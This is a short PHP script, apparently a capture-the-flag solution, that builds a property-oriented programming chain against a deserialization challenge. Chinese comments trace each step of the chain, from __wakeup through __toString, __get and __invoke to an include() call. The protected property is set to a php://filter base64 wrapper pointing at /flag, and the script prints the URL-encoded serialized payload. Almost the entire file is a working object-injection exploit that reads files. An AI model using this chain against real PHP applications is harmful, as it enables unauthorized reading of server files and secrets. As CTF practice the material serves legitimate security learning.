<?php

/***************************pop your 2022*****************************/

class Road_is_Long{
    public $page;
    public $string;
    public function __construct($file='index.php'){
        $this->page = $file;
    }
    public function __toString(){
        return $this->string->page; // 2 . 这里的string 是对象 访问 page 属性, 如果访问不存在的属性 就跳转到 __get
    }

    public function __wakeup(){ // 反序列自动调用
         // 1 . 如果 page 是对象，自动调用 tostring,
    }
}

class Try_Work_Hard{
    protected  $var = "php://filter/convert.base64-encode/resource=/flag";
    public function append($value){
        include($value);
    }
    public function __invoke(){
        $this->append($this->var); // 4 . append函数 往当前容器中添加东西
    }
}

class Make_a_Change{
    public $effort;
    public function __construct(){
        $this->effort = array();
    }

    public function __get($key){
        $function = $this->effort;
        return $function(); // 3 . 如果调用对象 就跳转到 __invoke
    }
}
/**********************Try to See flag.php*****************************/

$a = new Road_is_Long();
$b = new Try_Work_Hard();
$c = new Make_a_Change();

$a -> page = $a;
$a -> string = $c;
$c -> effort = $b;


echo urlencode(serialize($a));

?>